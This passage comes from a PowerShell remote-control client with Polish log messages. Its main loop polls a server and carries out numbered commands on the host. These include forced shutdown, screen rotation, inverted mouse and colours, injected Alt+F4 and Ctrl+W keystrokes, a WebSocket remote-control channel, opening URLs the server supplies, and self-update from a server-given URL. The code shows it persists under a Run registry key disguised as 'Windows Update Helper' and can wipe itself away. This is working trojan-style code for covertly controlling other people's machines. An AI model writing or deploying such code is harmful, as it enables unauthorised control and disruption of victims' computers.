                $headers['X-Audio-Sync-Status'] = 'success'
                $audioSyncPending = $false
                Write-Log 'Wysylam jednorazowa liste urzadzen audio do panelu.' Cyan
            } catch {
                $headers['X-Audio-Sync-Status'] = 'failed'
                $messageBytes = [System.Text.Encoding]::UTF8.GetBytes($_.Exception.Message)
                $headers['X-Audio-Sync-Message'] = [Convert]::ToBase64String($messageBytes)
                $audioSyncPending = $false
                Write-Log "Nie udalo sie zsynchronizowac urzadzen audio: $($_.Exception.Message)" Yellow
            }
        }

        $response = Invoke-WebRequest -Method Get -Uri $url -Headers $headers -UserAgent 'pro-poll-client/1.0' -UseBasicParsing -TimeoutSec 15
        $raw = $response.Content.Trim()

        if ($pendingUpdateRequestId -and $pendingUpdateStatus) {
            Write-Log 'Panel potwierdzil uruchomienie nowej wersji.' Green
            $pendingUpdateRequestId = ''
            $pendingUpdateStatus = ''
        }

        if ($openUrlAckSentId) {
            $serverHasOpenUrl = [string]$response.Headers['X-Open-URL-Requested'] -eq 'true'
            $serverOpenUrlId = [string]$response.Headers['X-Open-URL-Request-Id']
            if (-not $serverHasOpenUrl -or $serverOpenUrlId -ne $openUrlAckSentId) {
                Write-Log 'Panel potwierdzil wynik polecenia URL.' Green
                $pendingOpenUrlAckId = ''
                $pendingOpenUrlAckStatus = ''
                $pendingOpenUrlAckMessage = ''
            }
        }

        if ($raw -match ',') {
            $parts = $raw -split ',', 2
            $target = $parts[0].Trim()
            $value = $parts[1].Trim()
        } else {
            $target = 'all'
            $value = $raw
        }

        # Reset flag jednorazowych
        if ($value -ne "2")  { $youtubeStarted  = $false }
        if ($value -ne "8")  { $ctrlWStarted    = $false }
        if ($value -ne "9")  { $altF4Started    = $false }
        if ($value -ne "12") { $msg12Shown      = $false }
        if ($value -ne "13") { $msg13Shown      = $false }
        if ($value -ne "14") { $color14Started  = $false }
        if ($value -ne "15") { $color15Started  = $false }
        if ($value -ne "16") { $color16Started  = $false }
    
        $audioSettings = $null
        try {
            $encodedAudioSettings = [string]$response.Headers['X-Audio-Settings']
            if ($encodedAudioSettings) {
                $settingsJson = [System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($encodedAudioSettings))
                $audioSettings = ConvertFrom-Json -InputObject $settingsJson -ErrorAction Stop
            }
        } catch {
            Write-Log "Nie udalo sie odczytac ustawien audio z odpowiedzi: $($_.Exception.Message)" Yellow
        }
        $messageSettings = $null
        try {
            $encodedMessageSettings = [string]$response.Headers['X-Message-Settings']
            if ($encodedMessageSettings) {
                $messageSettingsJson = [System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($encodedMessageSettings))
                $messageSettings = ConvertFrom-Json -InputObject $messageSettingsJson -ErrorAction Stop
            }
        } catch {
            Write-Log "Nie udalo sie odczytac ustawien komunikatow: $($_.Exception.Message)" Yellow
        }
        if ([string]$response.Headers['X-Audio-Sync-Requested'] -eq 'true') {
            $audioSyncPending = $true
        }

        if ($target -eq 'all' -or $target -eq $computerName -or $target -eq $computerId) {
            Write-Log "Odczytano wartosc '$value' dla ID $computerId."

            switch ([string]$value) {
                "-3" {
                    $checkInterval = 3
                    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [-3] Odstep zmieniony na 3 sekundy" -ForegroundColor Cyan
                }
                "-2" {
                    $checkInterval = 300
                    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [-2] Odstep zmieniony na 5 minut" -ForegroundColor Cyan
                }
                "-1" {
                    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [-1] Usuwam skrypt, wpis rejestru i koncze program" -ForegroundColor Red
                    Remove-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "Windows Update Helper" -ErrorAction SilentlyContinue
                    if (Test-Path $scriptPath) { Remove-Item $scriptPath -Force }
                    exit
                }
                "1" {
                    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [1] Uruchamiam YT, czekam $watchTime s, potem wylaczam PC" -ForegroundColor Yellow
                    Start-Process $youtubeUrl
                    Start-Sleep 5
                    Add-Type -AssemblyName System.Windows.Forms
                    [System.Windows.Forms.SendKeys]::SendWait("f")
                    Start-Sleep $watchTime
                    Stop-Computer -Force
                }
                "2" {
                    if (-not $youtubeStarted) {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [2] Pobieram konfiguracje URL..." -ForegroundColor Yellow
                        
                        try {
                            # Dynamiczne pobranie z $url/url.txt z uzyciem naglowka $headers
                            $urlResponse = (Invoke-WebRequest -Uri "$url/url.txt" -Headers $headers -UseBasicParsing -TimeoutSec 5).Content
                            $lines = $urlResponse -split "`r?`n" | Where-Object { $_.Trim() -ne "" }
                            if ($lines.Count -ge 2) {
                                $targetUrl = $lines[0].Trim()
                                $mode      = $lines[1].Trim()
                                Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Otwieram: $targetUrl (Tryb: $mode)" -ForegroundColor Yellow
                                Start-Process $targetUrl
                                switch ($mode) {
                                    "1" {
                                        # 1: Zwykle otwarcie URL
                                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [1] URL otwarty standardowo" -ForegroundColor Green
                                    }
                                    "2" {
                                        # 2: Otwarcie URL + F11 (pelny ekran przegladarki)
                                        Start-Sleep -Seconds 5
                                        [System.Windows.Forms.SendKeys]::SendWait("{F11}")
                                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [2] Aktywowano F11" -ForegroundColor Green
                                    }
                                    "3" {
                                        # 3: Otwarcie wideo jako YouTube (fullscreen klawiszem F)
                                        Start-Sleep -Seconds 5
                                        [System.Windows.Forms.SendKeys]::SendWait("f")
                                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [3] Wideo powiekszone (F)" -ForegroundColor Green
                                    }
                                    default {
                                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Nieznany tryb '$mode' - otwarto sam link" -ForegroundColor DarkYellow
                                    }
                                }
                                $youtubeStarted = $true
                            } else {
                                Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Plik url.txt nie zawiera 2 linii!" -ForegroundColor Red
                            }
                        } catch {
                            Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Blad pobierania url.txt: $_" -ForegroundColor Red
                        }
                    } else {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [2] Akcja URL juz wykonana, pomijam" -ForegroundColor Gray
                    }
                }
                "3" {
                    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [3] Wylaczam PC" -ForegroundColor Red
                    Stop-Computer -Force
                }
                "4" {
                    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [4] Obracam ekrany o 180" -ForegroundColor Magenta
                    Set-AllRotations 2
                }
                "5" {
                    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [5] Przywracam normalny obrot" -ForegroundColor Magenta
                    Set-AllRotations 0
                }
                "6" {
                    if (-not $mouseJobStarted) {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [6] Odwracam sterowanie myszka" -ForegroundColor Magenta
                        Start-MouseInversion
                        $mouseJobStarted = $true
                    } else {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [6] Inwersja myszki juz aktywna, pomijam" -ForegroundColor Gray
                    }
                }
                "7" {
                    if ($mouseJobStarted) {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [7] Przywracam normalne sterowanie myszka" -ForegroundColor Magenta
                        Stop-MouseInversion
                        $mouseJobStarted = $false
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Myszka przywrocona do normy" -ForegroundColor Green
                    } else {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [7] Inwersja myszki nie byla aktywna" -ForegroundColor Gray
                    }
                }
                "8" {
                    if (-not $ctrlWStarted) {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [8] Wysylam Ctrl+W" -ForegroundColor Cyan
                        Add-Type -AssemblyName System.Windows.Forms
                        [System.Windows.Forms.SendKeys]::SendWait("^w")
                        $ctrlWStarted = $true
                    } else {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [8] Ctrl+W juz wyslany, pomijam" -ForegroundColor Gray
                    }
                }
                "9" {
                    if (-not $altF4Started) {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [9] Wysylam Alt+F4" -ForegroundColor Cyan
                        Add-Type -AssemblyName System.Windows.Forms
                        [System.Windows.Forms.SendKeys]::SendWait("%{F4}")
                        $altF4Started = $true
                    } else {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [9] Alt+F4 juz wyslany, pomijam" -ForegroundColor Gray
                    }
                }
                "10" {
                    if (-not $wsJob) {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [10] Uruchamiam WebSocket remote control" -ForegroundColor Cyan
                        Start-WsControl
                    } else {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [10] WebSocket juz aktywny, pomijam" -ForegroundColor Gray
                    }
                }
                "11" {
                    if ($wsJob) {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [11] Zatrzymuje WebSocket remote control" -ForegroundColor Cyan
                        Stop-WsControl
                    } else {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [11] WebSocket nie byl aktywny" -ForegroundColor Gray
                    }
                }
                "12" {
                    if (-not $msg12Shown) {
                        try { Show-ConfiguredTopmostMessage -Command '12' -Settings $messageSettings }
                        catch { Write-Log "Nie udalo sie wyswietlic komunikatu 12: $($_.Exception.Message)" Yellow }
                        $msg12Shown = $true
                    }
                }
                "13" {
                    if (-not $msg13Shown) {
                        try { Show-ConfiguredLargeTopmostMessage -Settings $messageSettings }
                        catch { Write-Log "Nie udalo sie wyswietlic komunikatu 13: $($_.Exception.Message)" Yellow }
                        $msg13Shown = $true
                    }
                }
                "14" {
                    if (-not $color14Started) {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [14] Inwersja kolorow ekranu" -ForegroundColor Magenta
                        Ensure-MAG
                        $e = New-Object MCE
                        $e.t = [float[]](-1,0,0,0,0, 0,-1,0,0,0, 0,0,-1,0,0, 0,0,0,1,0, 1,1,1,0,1)
                        [MAG]::MagSetFullscreenColorEffect([ref]$e) | Out-Null
                        $color14Started = $true
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Inwersja kolorow aktywna" -ForegroundColor Green
                    } else {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [14] Inwersja juz aktywna, pomijam" -ForegroundColor Gray
                    }
                }
                "15" {
                    if (-not $color15Started) {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [15] Czarnobialy ekran" -ForegroundColor Magenta
                        Ensure-MAG
                        $e = New-Object MCE
                        $e.t = [float[]](0.299,0.299,0.299,0,0, 0.587,0.587,0.587,0,0, 0.114,0.114,0.114,0,0, 0,0,0,1,0, 0,0,0,0,1)
                        [MAG]::MagSetFullscreenColorEffect([ref]$e) | Out-Null
                        $color15Started = $true
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Czarnobialy tryb aktywny" -ForegroundColor Green
                    } else {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [15] Czarnobialy juz aktywny, pomijam" -ForegroundColor Gray
                    }
                }
                "16" {
                    if (-not $color16Started) {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [16] Przywracam normalne kolory" -ForegroundColor Magenta
                        Ensure-MAG
                        $e = New-Object MCE
                        $e.t = [float[]](1,0,0,0,0, 0,1,0,0,0, 0,0,1,0,0, 0,0,0,1,0, 0,0,0,0,1)
                        [MAG]::MagSetFullscreenColorEffect([ref]$e) | Out-Null
                        $color16Started = $true
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Kolory przywrocone do normy" -ForegroundColor Green
                    } else {
                        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [16] Kolory juz normalne, pomijam" -ForegroundColor Gray
                    }
                }
                "17" {
                    $panelFps = [string]$response.Headers['X-Overlay-FPS']
                    if (-not $script:overlayStarted) {
                        Write-Log '[17] Uruchamiam nakladke Hz' Magenta
                        $hz = Get-OverlayHz -Fallback 5 -PanelValue $panelFps
                        Write-Log "Nakladka: $hz FPS. Wartosc z panelu aktualizuje sie przy pollu." Cyan
                        Start-HzOverlay -Hz $hz
                    } elseif ($script:overlayJob -and $script:overlayJob.State -eq 'Running') {
                        $newHz = $script:overlayHz
                        if (-not [string]::IsNullOrWhiteSpace($panelFps)) {
                            $newHz = Get-OverlayHz -Fallback $script:overlayHz -PanelValue $panelFps -Quiet
                        } elseif (([DateTime]::UtcNow - $script:lastOverlayHzCheckUtc).TotalSeconds -ge 10) {
                            $newHz = Get-OverlayHz -Fallback $script:overlayHz -Quiet
                            $script:lastOverlayHzCheckUtc = [DateTime]::UtcNow
                        }
                        if ($newHz -ne $script:overlayHz) {
                            Write-Log "Zmieniam FPS nakladki z $($script:overlayHz) na $newHz." Cyan
                            Stop-HzOverlay
                            Start-HzOverlay -Hz $newHz
                        }
                    } elseif ($script:overlayStarted) {
                        Write-Log 'Proces nakladki zakonczyl sie; czyszcze stan przed ponownym uruchomieniem.' Yellow
                        Stop-HzOverlay
                    }
                }
                "18" {
                    if ($script:overlayStarted -or $script:overlayJob) {
                        Write-Log '[18] Zatrzymuje nakladke Hz.' Magenta
                        Stop-HzOverlay
                        Write-Log 'Nakladka zamknieta.' Green
                    } else {
                        Write-Log '[18] Nakladka nie byla aktywna.' DarkGray
                    }
                }
                '19' {
                    if ($lastActionValue -ne '19') {
                        Write-Log '[19] Odtwarzam dzwiek skonfigurowany w panelu.' Cyan
                        Start-PanelAudioPlayback -Settings $audioSettings
                    }
                }
                default {
                    if ($lastActionValue -ne $value) {
                        Write-Log "Nieznana wartosc: '$value'." DarkGray
                    }
                }
            }

            $lastActionValue = [string]$value
        } else {
            Write-Log "Pomijam wartosc dla '$target'; moje ID to '$computerId'." DarkGray
        }

        if ($response.Headers['X-Update-Requested'] -eq 'true') {
            $requestId = [string]$response.Headers['X-Update-Request-Id']
            $version = [string]$response.Headers['X-Update-Version']
            $updateUrl = [string]$response.Headers['X-Update-Url']
            Write-Log "Polecenie aktualizacji: wersja $version, URL $updateUrl" Yellow
            Invoke-SelfUpdate -RequestId $requestId -Version $version -UpdateUrl $updateUrl | Out-Null
        }

        if ([string]$response.Headers['X-Open-URL-Requested'] -eq 'true') {
            $openUrlRequestId = [string]$response.Headers['X-Open-URL-Request-Id']
            if ($pendingOpenUrlAckId -eq $openUrlRequestId -and $pendingOpenUrlAckStatus) {
                Write-Log 'Czekam na potwierdzenie serwera dla polecenia URL.' DarkGray
            } else {
                $openUrlMode = [string]$response.Headers['X-Open-URL-Mode']
                $encodedOpenUrl = [string]$response.Headers['X-Open-URL']
                try {
                    Write-Log "Otrzymano polecenie URL, tryb $openUrlMode." Cyan
                    $openUrlResult = Invoke-PanelUrlOpen -RequestId $openUrlRequestId -EncodedUrl $encodedOpenUrl -Mode $openUrlMode
                    $pendingOpenUrlAckId = $openUrlRequestId
                    $pendingOpenUrlAckStatus = 'opened'
                    $pendingOpenUrlAckMessage = $openUrlResult
                    Write-Log $openUrlResult Green
                } catch {
                    $pendingOpenUrlAckId = $openUrlRequestId
                    $pendingOpenUrlAckStatus = 'failed'
                    $pendingOpenUrlAckMessage = $_.Exception.Message
                    Write-Log "Nie udalo sie wykonac polecenia URL: $($_.Exception.Message)" Yellow
                }
            }
        }
    } catch {
        Write-Log "BLAD pobierania: $($_.Exception.Message)" Red
    }

    # Flush logow z jobow
    if ($wsJob) {
        Receive-Job -Job $wsJob -ErrorAction SilentlyContinue | ForEach-Object { Write-Host $_ }
    }
    if ($script:overlayJob) {
        Receive-Job -Job $script:overlayJob -ErrorAction SilentlyContinue | ForEach-Object { Write-Host $_ }
    }

    Start-Sleep -Seconds $checkInterval
}
} finally {
    if ($script:overlayStarted -or $script:overlayJob -or $script:overlayStopEvent) {
        Write-Log 'Zamykanie glownej petli; sprzatam nakladke.' DarkGray
        Stop-HzOverlay
    }
}
